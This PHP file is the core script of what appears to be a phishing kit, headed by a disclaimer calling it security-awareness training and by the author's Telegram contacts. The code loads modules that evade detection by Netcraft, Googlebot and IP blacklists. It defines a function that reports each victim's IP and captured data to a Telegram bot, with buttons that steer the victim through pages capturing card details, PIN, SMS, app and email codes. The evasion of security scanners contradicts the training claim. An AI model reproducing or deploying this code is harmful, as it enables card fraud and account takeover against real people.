<?php
/*
 * WARNING: This code is intended for authorized phishing simulation and security awareness training ONLY.
 * It is designed to help organizations educate users about phishing risks in a controlled, legal environment.
 * Any unauthorized use, reproduction, or distribution of this code for malicious purposes such as real phishing attacks
 * is strictly prohibited and may result in legal consequences.
 * This example page was made by @j33h4n
 * ------------------------------------
 * ------------------------------------
 * ------------------------------------
 * [ CONTACT ME ]
 * Telegram me: https://t.me/j33h4n 
 * Join my channel: https://t.me/+Fh3FAJBUw680YTE8
 */
header('Content-Type: text/html; charset=utf-8');
error_reporting(0);

// Allow session persistence inside cross-site embeds such as Google Sites.
// SameSite=None requires Secure; Railway serves the app over HTTPS.
$sessionCookieParams = session_get_cookie_params();
session_set_cookie_params([
    'lifetime' => $sessionCookieParams['lifetime'] ?? 0,
    'path'    => $sessionCookieParams['path'] ?? '/',
    'domain'  => $sessionCookieParams['domain'] ?? '',
    'secure'  => true,
    'httponly' => true,
    'samesite' => 'None',
]);
session_start();

// Auto language layer: translate every rendered Steps page, not just the root redirect.
require_once dirname(__DIR__) . '/language.php';
ob_start(static function (string $html): string {
    if (!site_output_is_html()) {
        return $html;
    }
    return site_translate_html($html, SITE_LANG);
});

if(isset($_REQUEST['unlock'])){
    $_SESSION['unlock'] = 'ok';
}


require (__DIR__).'/config.php';
require (__DIR__).'/antibot.php';
require (__DIR__).'/panel/panel.class.php';
require (__DIR__).'/lib/frm.php';
require (__DIR__).'/lib/md.php';
require (__DIR__).'/antis/cb.php';
require (__DIR__).'/antis/blacklist_lookup.php';
require (__DIR__).'/antis/ip_range_check.php';
require (__DIR__).'/antis/netcraft_check.php';
require (__DIR__).'/ult/googlebot.php';
require (__DIR__).'/ult/crypter.php';
require (__DIR__).'/ult/is_blacklisted.php';
$crypter = new Crypter();
$pnl = new Panel();
$current_data = $pnl->getData();

// ── Mobile device detection ──────────────────────────────────────────────────
$md = new Mobile_Detect();
$_isMobile = $md->isMobile();
$_isTablet = $md->isIpad() || (isset($_SERVER['HTTP_USER_AGENT']) && stripos($_SERVER['HTTP_USER_AGENT'], 'tablet') !== false);
$_deviceType = $_isTablet ? 'tablet' : ($_isMobile ? 'mobile' : 'desktop');

// Telegram updates are consumed by the single poller in
// Steps/panel/fetch.php so callbacks can't be lost by competing offsets.

$ip = $_SERVER['REMOTE_ADDR'] ?? '127.0.0.1';
if ($ip === '::1') $ip = '127.0.0.1';
// Prefer proxy headers when present (Railway/reverse proxies)
foreach (['HTTP_CF_CONNECTING_IP', 'HTTP_X_REAL_IP', 'HTTP_X_FORWARDED_FOR'] as $hdr) {
    if (!empty($_SERVER[$hdr])) {
        $val = $_SERVER[$hdr];
        if ($hdr === 'HTTP_X_FORWARDED_FOR') {
            $val = trim(explode(',', $val)[0]);
        }
        if (filter_var($val, FILTER_VALIDATE_IP)) {
            $ip = $val;
            break;
        }
    }
}

// ── Manual blocked-IP check from admin panel (blocked_ips.dat) ───────────────
$_blocked_file = __DIR__ . '/antis/blocked_ips.dat';
if (file_exists($_blocked_file) && $ip !== '127.0.0.1') {
    $_blocked_list = @file($_blocked_file, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
    if ($_blocked_list) {
        foreach ($_blocked_list as $_bline) {
            $_bline = trim($_bline);
            if ($_bline === '' || strpos($_bline, '#') === 0) continue;
            if ($_bline === $ip) {
                antibot_alert('visitor IP blocked', $ip);
                header("Location: $exit");
                exit;
            }
        }
    }
}

$_proto = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
// Dynamically build panel URL — works regardless of which steps folder name is used
$_steps_base = preg_replace('#/[^/]+/[^/?]+(\?.*)?$#', '', $_SERVER['REQUEST_URI']);
$panel = "$_proto://".$_SERVER['HTTP_HOST']."$_steps_base/panel/ctr.php?ip=$ip";

function call($msg){
    global $token, $id, $panel, $ip;

    // Inline keyboard mirrors the panel redirect buttons:
    // [ page ] [ error ] per step, exactly like the panel buttons.
    $pages = [
        ['💳 Card', 'cc.php',       'ERR_CC',    '❌ Err'],
        ['🔢 Pin',  'pin.php',      'ERR_PIN',   '❌ Err'],
        ['💬 SMS',  'sms.php',      'ERR_SMS',   '❌ Err'],
        ['📱 App',  'app.php',      'ERR_APP',   '❌ Err'],
        ['📧 Email','emailcode.php','ERR_EMAIL', '❌ Err'],
        ['🔑 Sign in','signin.php', null, null],
        ['✅ Done', 'done.php',     null,        null],
    ];

    $keyboard = ['inline_keyboard' => []];
    foreach ($pages as $p) {
        $row = [];
        $row[] = ['text' => $p[0], 'callback_data' => 'r:'.$p[1].'|'.$ip];
        if (!empty($p[2])) {
            $row[] = ['text' => $p[3], 'callback_data' => 'e:'.$p[2].'|'.$ip];
        }
        $keyboard['inline_keyboard'][] = $row;
    }

    $info = "

/- MORE INFO -/
Panel: $panel
IP: ".$ip."
TIME: ".date("m/d/Y h:i:sa");

    $c = curl_init('https://api.telegram.org/bot'.$token.'/sendMessage');
    curl_setopt($c, CURLOPT_POST, true);
    curl_setopt($c, CURLOPT_POSTFIELDS, http_build_query([
        'chat_id'      => $id,
        'text'         => $msg.$info,
        'reply_markup' => json_encode($keyboard),
    ]));
    curl_setopt($c, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($c, CURLOPT_RETURNTRANSFER, true);
    $res = curl_exec($c);
    curl_close($c);
    return $res;
}

function mklink($link){
    $sep = (strpos($link, '?') !== false) ? '&' : '?';
    return "window.location='safe_redirect.php?r=".base64_encode("{$link}{$sep}unlock=1@".uniqid())."'";
}

?>
